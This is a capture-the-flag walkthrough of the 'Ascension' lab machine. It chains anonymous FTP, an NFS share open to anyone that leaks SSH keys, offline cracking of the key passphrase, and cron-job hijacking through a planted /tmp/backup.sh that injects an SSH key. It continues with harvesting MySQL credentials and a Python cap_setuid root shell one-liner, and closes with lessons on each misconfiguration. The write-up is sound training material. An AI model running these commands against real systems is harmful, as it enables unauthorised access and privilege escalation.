# Ascension

> [!NOTE]
> - **Platform:** HackSmarter Labs
> - **Difficulty:** Easy
> - **OS:** Ubuntu Linux
> - **Key Topics:** FTP Enumeration, NFS Misconfiguration, SSH Key Cracking, Cron Job Exploitation, MySQL Enumeration, Linux Capabilities Privilege Escalation

### Overview

As a member of the Hack Smarter Red Team, the mission is to perform a penetration test against an internal Linux server. The objective is to gain initial access, escalate privileges, and capture the flags at each stage.

## Reconnaissance

### Step 1: Port Scanning

I started with a RustScan to identify open services on the target:

```bash
$ rustscan -a 10.0.26.230 -- -A
```

```text
PORT      STATE SERVICE  VERSION
21/tcp    open  ftp      vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_-rw-r--r--    1 0        0             202 Sep 21 00:04 pwlist.txt
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.14
80/tcp    open  http     Apache httpd 2.4.58 ((Ubuntu))
111/tcp   open  rpcbind  2-4 (RPC #100000)
2049/tcp  open  nfs_acl  3 (RPC #100227)
34949/tcp open  mountd   1-3 (RPC #100005)
38757/tcp open  mountd   1-3 (RPC #100005)
39903/tcp open  nlockmgr 1-4 (RPC #100021)
50651/tcp open  mountd   1-3 (RPC #100005)
53725/tcp open  status   1 (RPC #100024)
```

Key findings from the scan:

- **FTP (21)** - Anonymous login allowed with a `pwlist.txt` file visible
- **SSH (22)** - OpenSSH 9.6p1 running
- **HTTP (80)** - Apache default page
- **NFS (2049)** - Network File System available for mounting

### Step 2: FTP Enumeration

The scan revealed anonymous FTP access. I connected and grabbed the password list:

```bash
$ ftp 10.0.26.230
Connected to 10.0.26.230.
220 (vsFTPd 3.0.5)
Name (10.0.26.230:kali): anonymous
331 Please specify the password.
Password:
230 Login successful.
ftp> ls
-rw-r--r--    1 0        0             202 Sep 21 00:04 pwlist.txt
ftp> get pwlist.txt
226 Transfer complete.
ftp> exit
```

The password list contained common passwords:

```text
password1
123456
letmein
qwerty
.....
```

### Step 3: NFS Enumeration

I checked for NFS shares available on the target:

```bash
$ showmount -e 10.0.26.230
```

```text
Export list for 10.0.26.230:
/srv/nfs/user1 *
```

> [!TIP]
> **What is NFS?**
>
> Network File System (NFS) allows remote systems to mount directories over a network. When configured with `*` as the allowed hosts, anyone can mount the share - a common misconfiguration that can expose sensitive files.

I mounted the NFS share locally:

```bash
$ mkdir target-NFS
$ sudo mount -t nfs 10.0.26.230:/srv/nfs/user1 ./target-NFS -o nolock
```

Inside the share, I found SSH keys:

```bash
$ ls target-NFS/
id_rsa  id_rsa.pub
```

Examining the public key revealed the associated username:

![Public SSH key showing user1 as the owner](../assets/ascension/ssh-pubkey-user1.png)

The share name `/srv/nfs/user1` also hinted at the username being `user1`.

## Initial Access

### Step 4: Cracking the SSH Key

The private key was password-protected. I first tried the `pwlist.txt` wordlist from FTP, but it did not work. I then used `rockyou.txt` with John the Ripper:

```bash
$ ssh2john target-NFS/id_rsa > ssh.hash
$ john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
```

> [!TIP]
> **What is ssh2john?**
>
> `ssh2john` is a utility that converts password-protected SSH private keys into a hash format that John the Ripper can crack. It extracts the encrypted key material and outputs it in a format suitable for offline password attacks.

![John the Ripper successfully cracking the SSH key passphrase](../assets/ascension/john-ssh-crack.png)

The passphrase was cracked: `[REDACTED]`

### Step 5: SSH Access as user1

With the cracked passphrase, I connected to the target as `user1`:

```bash
$ ssh -i target-NFS/id_rsa user1@10.0.26.230
Enter passphrase for key 'target-NFS/id_rsa': [REDACTED]
```

![Successful SSH connection as user1](../assets/ascension/ssh-user1-shell.png)

> [!NOTE]
> **Flag 1** found at `/opt/user1/flag1.txt`

## Lateral Movement: user1 to user2

### Step 6: Process Monitoring with pspy

I transferred `pspy64` to the target to monitor processes running as other users:

> [!TIP]
> **What is pspy?**
>
> pspy is a command-line tool that monitors Linux processes without requiring root privileges. It is useful for discovering cron jobs and scheduled tasks that may be exploitable.

I discovered a script being executed by UID 1002:

![pspy output showing /tmp/backup.sh executed by UID=1002](../assets/ascension/pspy-backup-cron.png)

I identified the user associated with UID 1002:

```text
user1@ip-10-0-26-230:/tmp$ getent passwd 1002
user2:x:1002:1002::/home/user2:/bin/bash
```

### Step 7: Exploiting the Cron Job

The cron job executed `/tmp/backup.sh`, which did not exist. Since `/tmp` is world-writable, I created a malicious script to add my SSH public key to `user2`'s authorized_keys:

```text
#!/bin/bash
mkdir -p /home/user2/.ssh
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAI... kali@kali" >> /home/user2/.ssh/authorized_keys
chmod 700 /home/user2/.ssh
chmod 600 /home/user2/.ssh/authorized_keys
```

> [!NOTE]
> **Why does this work?** When a cron job runs a script that does not exist in a world-writable directory like `/tmp`, any user can create that script. The cron job will then execute our malicious code with the privileges of the user who owns the cron job (in this case, `user2`).

After waiting for the cron job to execute, I connected as `user2`:

```bash
$ ssh user2@10.0.26.230
user2@ip-10-0-26-230:~$
```

> [!NOTE]
> **Flag 2** found at `/opt/user2/flag2.txt`

## Lateral Movement: user2 to user3

### Step 8: WordPress Configuration Discovery

I ran `linpeas.sh` for automated enumeration and found WordPress database credentials:

![LinPEAS output showing wp-config.php with database credentials](../assets/ascension/linpeas-wpconfig.png)

- **Database:** wordpress
- **User:** wpuser
- **Password:** [REDACTED]

I also confirmed MySQL was running locally:

![Socket statistics showing MySQL listening on localhost:3306](../assets/ascension/mysql-socket.png)

### Step 9: Database Enumeration

I connected to MySQL and enumerated the database:

```text
user2@ip-10-0-26-230:~$ mysql -u wpuser -p
Enter password: [REDACTED]
```

```text
mysql> SHOW DATABASES;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| performance_schema |
| wordpress          |
+--------------------+

mysql> USE wordpress;
mysql> SHOW TABLES;
+---------------------+
| Tables_in_wordpress |
+---------------------+
| flags               |
| users               |
+---------------------+
```

**Flag 4** retrieved from the `flags` table:

```text
mysql> SELECT flag FROM flags;
+------------------------------------------+
| flag                                     |
+------------------------------------------+
| RkxBRzR...                               |
+------------------------------------------+
```

I also found credentials for `user3`:

```text
mysql> SELECT * FROM users;
+----+----------+---------------+
| id | username | password      |
+----+----------+---------------+
|  1 | user3    | [REDACTED] |
+----+----------+---------------+
```

### Step 10: Switching to user3

```text
user2@ip-10-0-26-230:~$ su user3
Password: [REDACTED]
user3@ip-10-0-26-230:~$
```

## Privilege Escalation: user3 to root

### Step 11: Linux Capabilities Abuse

In `user3`'s home directory, I found a suspicious Python binary. I checked for Linux capabilities:

```text
user3@ip-10-0-26-230:~$ getcap -r / 2>/dev/null
```

![getcap output showing python3 with cap_setuid=ep capability](../assets/ascension/python-setuid-cap.png)

The custom Python binary at `/home/user3/python3` had the `cap_setuid=ep` capability.

> [!TIP]
> **What are Linux Capabilities?**
>
> Linux capabilities allow fine-grained control over privileges instead of the traditional all-or-nothing root model. The `cap_setuid` capability permits a process to change its user ID. When set on an interpreter like Python, it can be abused to escalate to root by calling `os.setuid(0)`.

### Step 12: Root Shell

I used the Python binary to escalate to root:

```text
user3@ip-10-0-26-230:~$ /home/user3/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
root@ip-10-0-26-230:~#
```

> [!NOTE]
> **Flag 5** found at `/opt/user3/flag5.txt`

> [!NOTE]
> **Flag 6** found at `/opt/root/flag6.txt`

## Flags Summary

| Flag | Location | How Obtained |
| --- | --- | --- |
| Flag 1 | `/opt/user1/flag1.txt` | Initial access as user1 via NFS-leaked SSH key |
| Flag 2 | `/opt/user2/flag2.txt` | Lateral movement via cron job exploitation |
| Flag 3 | `/opt/ftpuser/flag3.txt` | Accessible after gaining foothold (FTP user's directory) |
| Flag 4 | MySQL `wordpress.flags` table | Database enumeration with discovered credentials |
| Flag 5 | `/opt/user3/flag5.txt` | Lateral movement via MySQL stored credentials |
| Flag 6 | `/opt/root/flag6.txt` | Privilege escalation via Python capabilities abuse |

## Tools Used

- **RustScan** - Fast port scanning
- **FTP** - Anonymous file retrieval
- **showmount** - NFS share enumeration
- **ssh2john** - SSH key hash extraction
- **John the Ripper** - Password cracking
- **pspy** - Process monitoring
- **LinPEAS** - Automated enumeration
- **MySQL** - Database enumeration
- **getcap** - Capability discovery

## Attack Chain Summary

```text
Anonymous FTP --> pwlist.txt (password wordlist)
        |
        v
NFS Share (*) --> user1's SSH keys (id_rsa, id_rsa.pub)
        |
        v
John the Ripper --> Cracked SSH passphrase
        |
        v
SSH as user1 --> FLAG 1
        |
        v
pspy --> Discovered /tmp/backup.sh cron job (UID 1002 = user2)
        |
        v
Malicious backup.sh --> SSH key injection to user2
        |
        v
SSH as user2 --> FLAG 2
        |
        v
LinPEAS --> wp-config.php MySQL credentials
        |
        v
MySQL enum --> user3 credentials from users table + FLAG 4
        |
        v
su user3 --> FLAG 5
        |
        v
getcap --> /home/user3/python3 with cap_setuid=ep
        |
        v
Python setuid(0) --> ROOT SHELL --> FLAG 6
```

## Key Takeaways

This machine demonstrated a chain of common misconfigurations:

1. **Anonymous FTP** - Exposed a password wordlist that hinted at weak credentials in the environment
2. **Misconfigured NFS** - World-readable exports (`*`) leaked SSH private keys
3. **Weak SSH key passphrase** - The key passphrase was crackable with rockyou.txt
4. **Insecure cron job** - Executed a non-existent script from a world-writable location
5. **Hardcoded database credentials** - WordPress `wp-config.php` contained plaintext credentials
6. **Plaintext passwords in database** - Allowed lateral movement to another user
7. **Dangerous Linux capabilities** - `cap_setuid` on a Python binary provided instant root access

Each step in this attack chain represents a common real-world misconfiguration. The key lesson is that security failures rarely exist in isolation - attackers chain together multiple weaknesses to achieve their objectives.

*Walkthrough by Zerotrace | HackSmarter Labs*
